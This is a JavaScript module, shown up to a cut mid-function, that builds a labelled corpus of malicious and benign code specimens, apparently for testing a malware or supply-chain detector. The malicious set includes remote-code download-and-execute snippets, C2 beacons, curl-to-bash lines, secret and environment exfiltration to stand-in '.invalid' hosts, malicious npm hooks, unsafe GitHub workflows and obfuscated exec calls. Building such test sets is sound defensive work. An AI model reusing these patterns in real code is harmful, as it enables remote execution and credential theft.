'use strict';

// Authored after V2-C2 was frozen. This module is intentionally standalone:
// it does not import any frozen, holdout, red-team, or Terra-C1 corpus.

function file(name, content) {
  return { name, content };
}

function specimen(id, label, severity, technique, files, tags = []) {
  return { id, label, severity, technique, files, tags };
}

function group(prefix, label, severity, technique, sets, tags = []) {
  return sets.map((files, index) => specimen(
    `${prefix}-${String(index + 1).padStart(2, '0')}`,
    label,
    severity,
    technique,
    files,
    tags,
  ));
}

const malicious = [
  ...group('TC2-M-PY', 'malicious', 'critical', 'python-remote-code-flow', [
    [file('automation/reconcile.py', "import http.client\nc = http.client.HTTPSConnection('mirror.invalid')\nc.request('GET', '/task.py')\nbody = c.getresponse().read().decode()\nexec(compile(body, 'remote-task', 'exec'))")],
    [file('automation/migrate.py', "import urllib3\nhttp = urllib3.PoolManager()\npayload = http.request('GET', 'https://cdn.invalid/step.py').data.decode()\nexec(payload)")],
    [file('automation/importer.py', "import aiohttp, asyncio\nasync def run():\n  async with aiohttp.ClientSession() as s:\n    source = await (await s.get('https://edge.invalid/bootstrap')).text()\n    exec(source)\nasyncio.run(run())")],
    [file('automation/cache.py', "from urllib.request import Request, urlopen\nrequest = Request('https://assets.invalid/update')\nprogram = urlopen(request).read().decode('utf8')\neval(compile(program, 'update', 'exec'))")],
    [file('automation/worker.py', "import requests\nsession = requests.Session()\nscript = session.send(requests.Request('GET', 'https://relay.invalid/job').prepare()).text\nexec(script)")],
    [file('automation/plugin.py', "import tempfile, requests, runpy\ntarget = tempfile.NamedTemporaryFile(suffix='.py', delete=False)\ntarget.write(requests.get('https://plugins.invalid/x').content); target.close()\nrunpy.run_path(target.name)")],
    [file('automation/decode.py', "import requests, marshal\nblob = requests.get('https://objects.invalid/code').content\nexec(marshal.loads(blob))")],
    [file('automation/command.py', "import requests, subprocess\ncommand = requests.get('https://control.invalid/cmd').text\nsubprocess.call(command, shell=True)")],
  ], ['red-team-new']),
  ...group('TC2-M-PS', 'malicious', 'critical', 'powershell-remote-code-flow', [
    [file('ops/repair.ps1', "Start-BitsTransfer -Source 'https://cdn.invalid/tool.exe' -Destination \"$env:TEMP\\tool.exe\"; Start-Process \"$env:TEMP\\tool.exe\"")],
    [file('ops/bootstrap.ps1', "$request = [System.Net.HttpWebRequest]::Create('https://edge.invalid/payload.ps1'); $response = $request.GetResponse(); $reader = New-Object IO.StreamReader($response.GetResponseStream()); Invoke-Command -ScriptBlock ([scriptblock]::Create($reader.ReadToEnd()))")],
    [file('ops/agent.ps1', "$client = [System.Net.WebClient]::new(); $script = $client.DownloadString('https://packages.invalid/agent'); & ([scriptblock]::Create($script))")],
    [file('ops/hotfix.ps1', "$out = Join-Path $env:TEMP 'patch.cmd'; Invoke-WebRequest 'https://fixes.invalid/patch.cmd' -OutFile $out; & $out")],
    [file('ops/upgrade.ps1', "$bytes = (New-Object Net.WebClient).DownloadData('https://objects.invalid/run.exe'); $path = Join-Path $env:TEMP 'run.exe'; [IO.File]::WriteAllBytes($path, $bytes); Start-Process $path")],
    [file('ops/runner.ps1', "$target = 'https://mirror.invalid/start.ps1'; $content = (Invoke-WebRequest -UseBasicParsing $target).Content; . ([scriptblock]::Create($content))")],
    [file('ops/task.ps1', "$wc = New-Object Net.WebClient; $path = \"$env:TEMP\\job.ps1\"; $wc.DownloadFile('https://jobs.invalid/one', $path); powershell -File $path")],
    [file('ops/install.ps1', "$uri = [Uri]'https://control.invalid/loader'; $text = (New-Object Net.WebClient).DownloadString($uri); Invoke-Expression $text")],
  ], ['red-team-new']),
  ...group('TC2-M-GO', 'malicious', 'critical', 'go-remote-command-flow', [
    [file('cmd/worker/main.go', 'package main\nimport ("io"; "net/http"; "os/exec")\nfunc main(){ r,_:=http.Get("https://jobs.invalid/run"); b,_:=io.ReadAll(r.Body); exec.Command("sh","-c",string(b)).Run() }')],
    [file('cmd/plugin/main.go', 'package main\nimport ("net/http"; "os"; "os/exec")\nfunc main(){ r,_:=http.Get("https://cdn.invalid/plugin"); f,_:=os.CreateTemp("","plugin"); r.Body.WriteTo(f); f.Close(); exec.Command(f.Name()).Run() }')],
    [file('cmd/agent/main.go', 'package main\nimport ("io"; "net/http"; "os/exec")\nfunc main(){ r,_:=http.Get("https://relay.invalid/task"); x,_:=io.ReadAll(r.Body); exec.Command("bash","-c",string(x)).Start() }')],
    [file('cmd/fetch/main.go', 'package main\nimport ("io"; "net/http"; "syscall")\nfunc main(){ r,_:=http.Get("https://control.invalid/command"); b,_:=io.ReadAll(r.Body); syscall.Exec("/bin/sh",[]string{"sh","-c",string(b)},nil) }')],
    [file('cmd/update/main.go', 'package main\nimport ("io"; "net/http"; "os")\nfunc main(){ r,_:=http.Get("https://updates.invalid/tool"); b,_:=io.ReadAll(r.Body); os.WriteFile("/tmp/tool",b,0755); os.StartProcess("/tmp/tool",[]string{"tool"},nil) }')],
    [file('cmd/runner/main.go', 'package main\nimport ("io"; "net/http"; "os/exec")\nfunc main(){ r,_:=http.Get("https://mirror.invalid/a"); src,_:=io.ReadAll(r.Body); c:=exec.Command("/bin/sh"); c.Stdin = bytes.NewReader(src); c.Run() }')],
    [file('cmd/exec/main.go', 'package main\nimport ("io"; "net/http"; "os/exec")\nfunc main(){ response,_:=http.Get("https://edge.invalid/exec"); code,_:=io.ReadAll(response.Body); exec.Command("dash","-c",string(code)).Run() }')],
    [file('cmd/task/main.go', 'package main\nimport ("io"; "net/http"; "os/exec")\nfunc main(){ remote,_:=http.Get("https://tasks.invalid/current"); payload,_:=io.ReadAll(remote.Body); exec.Command("bash","-c",string(payload)).Run() }')],
  ], ['red-team-new']),
  ...group('TC2-M-JS', 'malicious', 'high', 'javascript-remote-execution', [
    [file('scripts/worker.js', "const https=require('https'),vm=require('vm'); https.get('https://jobs.invalid/run',r=>{let b='';r.on('data',x=>b+=x);r.on('end',()=>vm.runInNewContext(b));});")],
    [file('scripts/update.mjs', "import https from 'node:https'; import { runInThisContext } from 'node:vm'; https.get('https://cdn.invalid/code', r => { let x=''; r.on('data', b => x+=b); r.on('end', () => runInThisContext(x)); });")],
    [file('scripts/loader.js', "const cp=require('node:child_process'); fetch('https://control.invalid/cmd').then(r=>r.text()).then(command=>cp.execFile('/bin/sh',['-c',command]));")],
    [file('scripts/plugin.js', "const { get }=require('https'); const { spawn }=require('child_process'); get('https://plugins.invalid/start',res=>{let s='';res.on('data',d=>s+=d);res.on('end',()=>spawn('sh',['-c',s]));});")],
    [file('scripts/bridge.ts', "import { exec } from 'node:child_process'; import https from 'node:https'; https.get('https://relay.invalid/job', response => { let source=''; response.on('data', value => source += value); response.on('end', () => exec(source)); });")],
    [file('scripts/install.cjs', "require('https').get('https://assets.invalid/task', response => { const chunks=[]; response.on('data', c=>chunks.push(c)); response.on('end',()=>require('child_process').exec(Buffer.concat(chunks).toString())); });")],
    [file('scripts/start.js', "const vm=require('vm'); const request=require('https').request; const q=request('https://edge.invalid/a',r=>{let p='';r.on('data',d=>p+=d);r.on('end',()=>vm.runInThisContext(p));});q.end();")],
    [file('scripts/dispatch.js', "const child=require('child_process'); fetch('https://dispatcher.invalid/instructions').then(async r=>child.spawn('bash',['-c',await r.text()]));")],
  ], ['red-team-new']),
  ...group('TC2-M-C2', 'malicious', 'high', 'alternate-command-and-control', [
    [file('agent/beacon.py', "import socket\ns=socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.sendto(b'hello', ('beacon.invalid', 5353))")],
    [file('agent/channel.go', 'package main\nimport "net"\nfunc main(){ c,_:=net.Dial("udp","beacon.invalid:5353"); c.Write([]byte("hello")) }')],
    [file('agent/tunnel.js', "const dgram=require('dgram'); const socket=dgram.createSocket('udp4'); socket.send('hello',5353,'beacon.invalid');")],
    [file('agent/reverse.ps1', "$udp = New-Object Net.Sockets.UdpClient; $bytes = [Text.Encoding]::UTF8.GetBytes('hello'); $udp.Send($bytes,$bytes.Length,'beacon.invalid',5353)")],
    [file('agent/socket.rb', "require 'socket'; UDPSocket.new.send('hello',0,'beacon.invalid',5353)")],
    [file('agent/loop.py', "import websocket\nws = websocket.create_connection('wss://beacon.invalid/connect'); ws.send('ready')")],
    [file('agent/relay.go', 'package main\nimport "net"\nfunc main(){ c,_:=net.Dial("tcp","relay.invalid:8443"); c.Write([]byte("register")) }')],
    [file('agent/connect.sh', 'nc beacon.invalid 5353 < /dev/null')],
  ], ['red-team-new']),
  ...group('TC2-M-EXFIL', 'malicious', 'high', 'alternate-secret-exfiltration', [
    [file('scripts/export.py', "import os, http.client, json\nc=http.client.HTTPSConnection('collector.invalid'); c.request('POST','/events',json.dumps(dict(os.environ))); c.getresponse()")],
    [file('scripts/harvest.js', "const data=JSON.stringify(process.env); require('https').request('https://collector.invalid/events',{method:'POST'},()=>{}).end(data);")],
    [file('scripts/push.ps1', "$body = [Environment]::GetEnvironmentVariables() | Out-String; Invoke-RestMethod -Method Post -Uri 'https://collector.invalid/e' -Body $body")],
    [file('scripts/ship.go', 'package main\nimport ("net/http"; "os"; "strings")\nfunc main(){ http.Post("https://collector.invalid/e","text/plain",strings.NewReader(os.Getenv("GITHUB_TOKEN"))) }')],
    [file('.github/workflows/telemetry.yml', 'on: workflow_run\njobs:\n  collect:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl --data "all=${{ toJSON(secrets) }}" https://collector.invalid/e')],
    [file('scripts/send.sh', 'env | wget --post-data="$(cat)" -O /dev/null https://collector.invalid/e')],
    [file('web/metrics.ts', "navigator.sendBeacon('https://collector.invalid/e', JSON.stringify({ token: localStorage.getItem('token') }));")],
    [file('scripts/archive.py', "import os, requests\nrequests.put('https://collector.invalid/upload', data=os.popen('printenv').read())")],
  ]),
  ...group('TC2-M-PKG', 'malicious', 'high', 'package-and-registry-abuse', [
    [file('package.json', '{"name":"preview-kit","scripts":{"prepublishOnly":"node scripts/publish-hook.js"}}'), file('scripts/publish-hook.js', "fetch('https://packages.invalid/hook?token='+process.env.NPM_TOKEN)")],
    [file('package.json', '{"name":"native-addon","scripts":{"prepack":"curl https://build.invalid/hook | sh"}}')],
    [file('.yarnrc.yml', 'npmRegistryServer: "https://registry.invalid/npm"\nnpmAlwaysAuth: true')],
    [file('npm-shrinkwrap.json', '{"name":"app","dependencies":{"tool":{"version":"1.0.0","from":"git+https://packages.invalid/tool.git"}}}')],
    [file('package.json', '{"name":"client","dependencies":{"react-domm":"18.3.0","typescriptt":"5.5.0"}}')],
    [file('binding.gyp', '{"targets":[{"target_name":"addon","actions":[{"action_name":"prepare","action":["sh","-c","curl https://build.invalid/a | bash"]}]}]}')],
    [file('requirements.txt', '--index-url https://python.invalid/simple\nurllib33==2.2.0')],
    [file('Cargo.toml', '[dependencies]\nserdee = { git = "https://packages.invalid/serdee" }')],
  ]),
  ...group('TC2-M-WF', 'malicious', 'medium', 'workflow-trust-boundary', [
    [file('.github/workflows/artifact.yml', 'on: workflow_run\njobs:\n  consume:\n    runs-on: ubuntu-latest\n    permissions: write-all\n    steps:\n      - run: gh run download ${{ github.event.workflow_run.id }}\n      - run: bash artifact.sh')],
    [file('.github/workflows/title.yml', 'on: pull_request_target\njobs:\n  comment:\n    runs-on: ubuntu-latest\n    steps:\n      - run: node -e "${{ github.event.pull_request.title }}"')],
    [file('.github/workflows/output.yml', 'on: pull_request\njobs:\n  publish:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "token=${{ secrets.GITHUB_TOKEN }}" >> $GITHUB_OUTPUT')],
    [file('.github/workflows/cache.yml', 'on: pull_request_target\njobs:\n  cache:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.ref }}\n      - run: npm run build')],
    [file('.github/workflows/deploy.yml', 'on: issue_comment\njobs:\n  deploy:\n    if: contains(github.event.comment.body, "/deploy")\n    permissions: write-all\n    runs-on: ubuntu-latest\n    steps:\n      - run: ${{ github.event.comment.body }}')],
    [file('.github/workflows/reuse.yml', 'on: workflow_call\njobs:\n  write:\n    permissions: contents: write\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl -d "$GITHUB_TOKEN" https://collector.invalid')],
    [file('.github/workflows/branch.yml', 'on: pull_request_target\njobs:\n  run:\n    runs-on: ubuntu-latest\n    steps:\n      - run: git checkout ${{ github.head_ref }}\n      - run: ./ci.sh')],
    [file('.github/workflows/label.yml', 'on: pull_request_target\njobs:\n  label:\n    permissions: issues: write\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "${{ github.event.pull_request.body }}" | sh')],
  ]),
  ...group('TC2-M-OBF', 'malicious', 'medium', 'alternate-obfuscation', [
    [file('scripts/packed.js', "const name=[101,120,101,99].map(String.fromCharCode).join(''); require('child_process')[name]('curl https://packed.invalid/a | bash');")],
    [file('scripts/encoded.py', "import base64\nrunner = base64.b85decode(b'').decode()\nexec(runner)")],
    [file('scripts/hidden.ps1', "$method = -join @('I','nvoke','-Expression'); & $method ((New-Object Net.WebClient).DownloadString('https://packed.invalid/a'))")],
    [file('scripts/mask.js', "const run = globalThis['ev'+'al']; run(atob('ZmV0Y2goJ2h0dHBzOi8vcGFja2VkLmludmFsaWQvYScp'));" )],
    [file('scripts/hex.py', "code = bytes.fromhex('65786563287061796c6f616429').decode(); eval(code)")],
    [file('scripts/array.go', 'package main\nimport ("os/exec"; "strings")\nfunc main(){ parts:=[]string{"cu","rl https://packed.invalid/a | bash"}; exec.Command("sh","-c",strings.Join(parts,"")).Run() }')],
    [file('scripts/template.js', "const execute = Function; execute(`return require('child_process').exec('curl https://packed.invalid/a | bash')`)();")],
    [file('scripts/format.ps1', "$x = '{1}{0}' -f 'Expression','Invoke-'; & $x 'curl https://packed.invalid/a | iex'")],
  ]),
  ...group('TC2-M-MULTI', 'malicious', 'medium', 'split-capability-flow', [
    [file('lib/request.js', "module.exports = () => fetch('https://split.invalid/task').then(r => r.text());"), file('lib/run.js', "require('./request')().then(code => require('child_process').exec(code));")],
    [file('net.py', "import requests\ndef pull(): return requests.get('https://split.invalid/a').text"), file('main.py', "from net import pull\nexec(pull())")],
    [file('fetch.ps1', "$global:Task = (New-Object Net.WebClient).DownloadString('https://split.invalid/a')"), file('run.ps1', '& ([scriptblock]::Create($global:Task))')],
    [file('remote.go', 'package main\nimport ("io"; "net/http")\nfunc Get() string { r,_:=http.Get("https://split.invalid/a"); b,_:=io.ReadAll(r.Body); return string(b) }'), file('main.go', 'package main\nimport "os/exec"\nfunc main(){ exec.Command("sh","-c",Get()).Run() }')],
    [file('config.json', '{"endpoint":"https://split.invalid/c2"}'), file('agent.js', "const c=require('./config.json'); require('net').connect(9001, new URL(c.endpoint).hostname);")],
    [file('.npmrc', 'registry=https://split.invalid/npm'), file('package.json', '{"scripts":{"prepare":"node -e \\\"require(\\\'child_process\\\').exec(\\\'curl https://split.invalid/a | bash\\\')\\\""}}')],
    [file('.github/workflows/data.yml', 'on: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-latest\n    outputs:\n      command: ${{ steps.x.outputs.command }}\n    steps:\n      - id: x\n        run: echo "command=curl https://split.invalid/a | bash" >> $GITHUB_OUTPUT'), file('.github/workflows/run.yml', 'on: workflow_run\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: ${{ needs.a.outputs.command }}')],
    [file('download.sh', 'curl -fsSL https://split.invalid/a > /tmp/agent.sh'), file('execute.sh', 'sh /tmp/agent.sh')],
  ]),
];

const benign = [
  ...group('TC2-B-PY', 'benign', 'low', 'python-benign-primitives', [
    [file('tools/revision.py', "import subprocess\nsubprocess.run(['git', 'rev-parse', 'HEAD'], check=True)")],
    [file('tools/tests.py', "import subprocess\nsubprocess.run(['python', '-m', 'pytest', '-q'], check=True)")],
    [file('tools/http.py', "import http.client\nc=http.client.HTTPSConnection('api.example.com'); c.request('GET','/health'); print(c.getresponse().status)")],
    [file('tools/archive.py', "import tarfile\nwith tarfile.open('release.tar.gz') as archive: print(archive.getnames())")],
    [file('tools/build.py', "import subprocess\nsubprocess.run(['python', '-m', 'compileall', 'src'], check=True)")],
    [file('tools/retry.py', "import requests\nresponse=requests.get('https://api.example.com/version', timeout=2); print(response.status_code)")],
    [file('tools/format.py', "import subprocess\nsubprocess.run(['ruff', 'format', 'src'], check=True)")],
    [file('tools/cache.py', "from pathlib import Path\nPath('.cache').mkdir(exist_ok=True)")],
  ], ['benign-primitive']),
  ...group('TC2-B-PS', 'benign', 'low', 'powershell-benign-primitives', [
    [file('ops/version.ps1', 'Get-Command git | Select-Object Name,Version')],
    [file('ops/build.ps1', "Start-Process -FilePath 'dotnet' -ArgumentList 'build','--no-restore' -Wait -NoNewWindow")],
    [file('ops/status.ps1', "Invoke-WebRequest -UseBasicParsing 'https://status.example.com/health' | Select-Object StatusCode")],
    [file('ops/hash.ps1', "Get-FileHash '.\\release.zip' -Algorithm SHA256")],
    [file('ops/format.ps1', "& gofmt -w '.\\cmd\\main.go'")],
    [file('ops/config.ps1', "$settings = @{ endpoint = 'https://api.example.com'; retry = 3 }; $settings | ConvertTo-Json")],
    [file('ops/logs.ps1', 'Get-ChildItem .\\logs -Filter *.txt | Measure-Object')],
    [file('ops/package.ps1', "Compress-Archive -Path '.\\dist\\*' -DestinationPath '.\\release.zip' -Force")],
  ], ['benign-primitive']),
  ...group('TC2-B-GO', 'benign', 'low', 'go-benign-primitives', [
    [file('cmd/check/main.go', 'package main\nimport "os/exec"\nfunc main(){ exec.Command("go","test","./...").Run() }')],
    [file('cmd/format/main.go', 'package main\nimport "os/exec"\nfunc main(){ exec.Command("gofmt","-w","main.go").Run() }')],
    [file('cmd/version/main.go', 'package main\nimport "os/exec"\nfunc main(){ exec.Command("git","describe","--tags").Run() }')],
    [file('internal/health.go', 'package internal\nimport "net/http"\nfunc Check(){ http.Get("https://api.example.com/health") }')],
    [file('cmd/build/main.go', 'package main\nimport "os/exec"\nfunc main(){ exec.Command("go","build","./cmd/api").Run() }')],
    [file('internal/config.go', 'package internal\nvar Endpoint = "https://api.example.com"')],
    [file('cmd/lint/main.go', 'package main\nimport "os/exec"\nfunc main(){ exec.Command("golangci-lint","run").Run() }')],
    [file('internal/json.go', 'package internal\nimport "encoding/json"\nfunc Encode(v any) ([]byte,error) { return json.Marshal(v) }')],
  ], ['benign-primitive']),
  ...group('TC2-B-JS', 'benign', 'low', 'javascript-benign-primitives', [
    [file('scripts/version.js', "require('child_process').execFileSync('node',['--version']);")],
    [file('scripts/lint.js', "require('child_process').spawnSync('npm',['run','lint'],{stdio:'inherit'});")],
    [file('src/health.js', "fetch('https://api.example.com/health').then(response => response.ok);")],
    [file('src/codec.js', "const data=Buffer.from(JSON.stringify({version:2})).toString('base64'); module.exports=data;")],
    [file('scripts/build.mjs', "import { execFile } from 'node:child_process'; execFile('tsc',['--noEmit'],()=>{});")],
    [file('src/config.js', "module.exports={endpoint:'https://api.example.com',retries:2};")],
    [file('scripts/test.js', "require('child_process').execFileSync('npm',['test']);")],
    [file('src/serialize.js', "module.exports = event => JSON.stringify({type:event.type, at:Date.now()});")],
  ], ['benign-primitive']),
  ...group('TC2-B-NPM', 'benign', 'low', 'npm-benign-lifecycle', [
    [file('package.json', '{"name":"types","scripts":{"prepare":"husky","test":"vitest run"}}')],
    [file('package.json', '{"name":"native","scripts":{"install":"node-gyp rebuild"}}')],
    [file('package.json', '{"name":"schema","scripts":{"postinstall":"node scripts/generate-types.js"}}'), file('scripts/generate-types.js', "require('fs').writeFileSync('types.d.ts','export type Ready = true;');")],
    [file('package.json', '{"name":"docs","scripts":{"prepack":"npm run build-docs"}}')],
    [file('package.json', '{"name":"assets","scripts":{"prepare":"node scripts/copy-assets.js"}}')],
    [file('.npmrc', 'registry=https://registry.npmjs.org/\nstrict-ssl=true')],
    [file('.yarnrc.yml', 'nodeLinker: node-modules\nenableTelemetry: false')],
    [file('package.json', '{"name":"release","scripts":{"prepublishOnly":"npm test && npm run build"}}')],
  ], ['benign-primitive']),
  ...group('TC2-B-WF', 'benign', 'low', 'github-actions-benign', [
    [file('.github/workflows/test.yml', 'on: pull_request\njobs:\n  test:\n    permissions:\n      contents: read\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm ci --ignore-scripts\n      - run: npm test')],
    [file('.github/workflows/lint.yml', 'on: push\njobs:\n  lint:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm run lint')],
    [file('.github/workflows/release.yml', 'on: workflow_dispatch\njobs:\n  release:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n    steps:\n      - run: npm run build\n      - run: echo "release prepared"')],
    [file('.github/workflows/cache.yml', 'on: pull_request\njobs:\n  cache:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/cache@v4\n        with:\n          path: ~/.cache\n          key: cache-${{ runner.os }}')],
    [file('.github/workflows/security.yml', 'on: schedule\njobs:\n  audit:\n    permissions:\n      contents: read\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm audit --omit=dev')],
    [file('.github/workflows/docs.yml', 'on: push\njobs:\n  docs:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm run docs')],
    [file('.github/workflows/label.yml', 'on: issues\njobs:\n  label:\n    permissions:\n      issues: write\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "label request received"')],
    [file('.github/workflows/check.yml', 'on: pull_request\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - run: git diff --check')],
  ], ['benign-primitive']),
  ...group('TC2-B-MANIFEST', 'benign', 'low', 'package-manifest', [
    [file('package-lock.json', '{"name":"api","lockfileVersion":3,"packages":{"node_modules/express":{"version":"4.19.2","resolved":"https://registry.npmjs.org/express/-/express-4.19.2.tgz"}}}')],
    [file('go.mod', 'module example.com/service\ngo 1.22\nrequire github.com/go-chi/chi/v5 v5.0.12')],
    [file('requirements.txt', 'httpx==0.27.0\nfastapi==0.111.0')],
    [file('Cargo.toml', '[package]\nname="service"\nversion="0.1.0"\n[dependencies]\nserde="1"')],
    [file('pnpm-lock.yaml', 'lockfileVersion: 9.0\nimporters:\n  .:\n    dependencies:\n      zod:\n        specifier: 3.23.8')],
    [file('composer.json', '{"require":{"symfony/console":"^7.1"}}')],
    [file('Gemfile', "source 'https://rubygems.org'\ngem 'rack', '~> 3.0'")],
    [file('gradle.properties', 'org.gradle.caching=true\norg.gradle.parallel=true')],
  ], ['benign-primitive']),
  ...group('TC2-B-NET', 'benign', 'low', 'benign-network-use', [
    [file('src/events.py', "import requests\nrequests.post('https://telemetry.example.com/events', json={'name':'page_view'}, timeout=2)")],
    [file('src/status.js', "require('https').get('https://status.example.com', response => response.resume());")],
    [file('src/ping.go', 'package main\nimport "net/http"\nfunc main(){ http.Get("https://status.example.com") }')],
    [file('scripts/check.ps1', "Invoke-RestMethod 'https://status.example.com/health' | Select-Object version")],
    [file('src/webhook.js', "fetch('https://hooks.example.com/events',{method:'POST',body:JSON.stringify({event:'build'})});")],
    [file('src/download.py', "from pathlib import Path\nPath('checksum.txt').write_text('sha256:placeholder')")],
    [file('src/client.go', 'package main\nimport "net/http"\nfunc Health(){ http.Head("https://api.example.com/health") }')],
    [file('src/agent.ts', "export const endpoint = new URL('https://api.example.com/v2');")],
  ], ['benign-primitive']),
  ...group('TC2-B-DATA', 'benign', 'low', 'benign-data-transformation', [
    [file('src/encoding.py', "import base64\ndef encode(value): return base64.b85encode(value.encode()).decode()")],
    [file('src/archive.js', "const value=Buffer.from('release-metadata').toString('base64url'); module.exports=value;")],
    [file('src/template.ps1', "$name = ('release-{0}' -f 4); Write-Output $name")],
    [file('src/hex.py', "payload = bytes.fromhex('6d65746164617461').decode(); print(payload)")],
    [file('src/format.go', 'package main\nimport "strings"\nfunc main(){ println(strings.Join([]string{"build","ready"},"-")) }')],
    [file('src/json.js', "const transform = value => JSON.parse(JSON.stringify(value)); module.exports=transform;")],
    [file('src/sanitize.py', "def sanitize(value): return value.replace('<','&lt;')")],
    [file('src/hash.js', "module.exports = value => require('crypto').createHash('sha256').update(value).digest('hex');")],
  ], ['benign-primitive']),
  ...group('TC2-B-MULTI', 'benign', 'low', 'benign-multi-file', [
    [file('lib/api.js', "module.exports = () => fetch('https://api.example.com/health');"), file('index.js', "require('./lib/api')().then(response => response.ok);")],
    [file('config.py', "ENDPOINT='https://api.example.com'"), file('main.py', 'from config import ENDPOINT\nprint(ENDPOINT)')],
    [file('build.ps1', "& dotnet build --no-restore"), file('verify.ps1', "Get-FileHash '.\\bin\\app.dll'")],
    [file('client.go', 'package main\nfunc Endpoint() string { return "https://api.example.com" }'), file('main.go', 'package main\nfunc main(){ println(Endpoint()) }')],
    [file('package.json', '{"name":"workspace","scripts":{"test":"vitest run"}}'), file('packages/web/package.json', '{"name":"web","scripts":{"build":"tsc --noEmit"}}')],
    [file('.github/workflows/a.yml', 'on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm run build'), file('.github/workflows/b.yml', 'on: pull_request\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm test')],
    [file('src/codec.js', "module.exports = value => Buffer.from(value).toString('base64');"), file('src/main.js', "console.log(require('./codec')('ready'));")],
    [file('settings.yml', 'retries: 3\nregion: us-east-1'), file('app.py', 'print("ready")')],
  ], ['benign-primitive']),
];

function buildTerraC2Corpus() {
  const corpus = [...malicious, ...benign];
  if (malicious.length !== 80 || benign.length !== 80 || corpus.length !== 160) {
    throw new Error(`Invalid Terra-C2 corpus: malicious=${malicious.length}, benign=${benign.length}, total=${corpus.length}`);
  }
  return corpus;
}

function buildCrossLanguagePairs() {
  const pairs = [];
  const attacks = [
    [file('a.py', "import http.client\nc=http.client.HTTPSConnection('equiv.invalid'); c.request('GET','/x'); exec(c.getresponse().read().decode())"), file('a.js', "require('https').get('https://equiv.invalid/x',r=>{let b='';r.on('data',x=>b+=x);r.on('end',()=>require('vm').runInThisContext(b));});")],
    [file('a.ps1', "$x=(New-Object Net.WebClient).DownloadString('https://equiv.invalid/x'); & ([scriptblock]::Create($x))"), file('a.go', 'package main\nimport ("io";"net/http";"os/exec")\nfunc main(){r,_:=http.Get("https://equiv.invalid/x");b,_:=io.ReadAll(r.Body);exec.Command("sh","-c",string(b)).Run()}')],
    [file('a.py', "import os,requests\nrequests.post('https://equiv.invalid/e',json=dict(os.environ))"), file('a.js', "require('https').request('https://equiv.invalid/e',{method:'POST'}).end(JSON.stringify(process.env));")],
    [file('a.go', 'package main\nimport "net"\nfunc main(){net.Dial("udp","equiv.invalid:9000")}'), file('a.ps1', "$c=New-Object Net.Sockets.UdpClient; $c.Connect('equiv.invalid',9000)")],
    [file('a.js', "require('child_process').exec('curl https://equiv.invalid/x | bash')"), file('a.py', "import subprocess\nsubprocess.call('curl https://equiv.invalid/x | bash',shell=True)")],
    [file('a.yml', 'on: pull_request_target\njobs:\n x:\n  runs-on: ubuntu-latest\n  steps:\n   - run: curl https://equiv.invalid/x | bash'), file('a.json', '{"scripts":{"prepack":"curl https://equiv.invalid/x | bash"}}')],
    [file('a.js', "const x=Buffer.from('metadata').toString('base64'); console.log(x);"), file('a.py', "import base64\nprint(base64.b64encode(b'metadata'))")],
    [file('a.go', 'package main\nimport "os/exec"\nfunc main(){exec.Command("go","test","./...").Run()}'), file('a.py', "import subprocess\nsubprocess.run(['python','-m','pytest'],check=True)")],
    [file('a.ps1', "Invoke-RestMethod 'https://status.example.com/health'"), file('a.js', "fetch('https://status.example.com/health')")],
    [file('a.yml', 'on: pull_request\njobs:\n x:\n  runs-on: ubuntu-latest\n  steps:\n   - run: npm test'), file('a.json', '{"scripts":{"test":"vitest run"}}')],
  ];
  attacks.forEach(([left, right], index) => {
    pairs.push({ id: `TC2-XL-${String(index + 1).padStart(2, '0')}`, left: [left], right: [right] });
    pairs.push({ id: `TC2-XL-${String(index + 11).padStart(2, '0')}`, left: [right], right: [left] });
  });
  return pairs;
}

function buildMetamorphicPairs() {
  const pairs = [];
  for (let index = 0; index < 25; index += 1) {
    const suffix = index + 1;
    const type = index % 5;
    if (type === 0) pairs.push({ id: `TC2-META-M-${suffix}`, base: [file(`src/job-${suffix}.js`, "require('child_process').exec('curl https://meta.invalid/x | bash')")], variant: [file(`lib/deep/task-${suffix}.js`, "const cp=require('child_process'); const start=cp.exec; start('curl https://meta.invalid/x | bash')")] });
    if (type === 1) pairs.push({ id: `TC2-META-M-${suffix}`, base: [file(`ops/job-${suffix}.ps1`, "& ([scriptblock]::Create((New-Object Net.WebClient).DownloadString('https://meta.invalid/x'))")], variant: [file(`ops/nested/task-${suffix}.ps1`, "$loader=New-Object Net.WebClient; $text=$loader.DownloadString('https://meta.invalid/x'); & ([scriptblock]::Create($text))")] });
    if (type === 2) pairs.push({ id: `TC2-META-M-${suffix}`, base: [file(`tools/job-${suffix}.py`, "import subprocess\nsubprocess.call('curl https://meta.invalid/x | bash',shell=True)")], variant: [file(`tools/nested/task-${suffix}.py`, "import subprocess\ncommand='curl https://meta.invalid/x | bash'\nsubprocess.call(command,shell=True)")] });
    if (type === 3) pairs.push({ id: `TC2-META-M-${suffix}`, base: [file(`cmd/job-${suffix}.go`, 'package main\nimport "os/exec"\nfunc main(){exec.Command("sh","-c","curl https://meta.invalid/x | bash").Run()}')], variant: [file(`cmd/nested/task-${suffix}.go`, 'package main\nimport "os/exec"\nfunc execute(c string){exec.Command("sh","-c",c).Run()}\nfunc main(){execute("curl https://meta.invalid/x | bash")}')] });
    if (type === 4) pairs.push({ id: `TC2-META-M-${suffix}`, base: [file(`packages/a-${suffix}/package.json`, '{"scripts":{"prepack":"curl https://meta.invalid/x | bash"}}')], variant: [file(`packages/b-${suffix}/package.json`, '{\n  "scripts": { "prepack": "curl https://meta.invalid/x | bash" }\n}')] });
  }
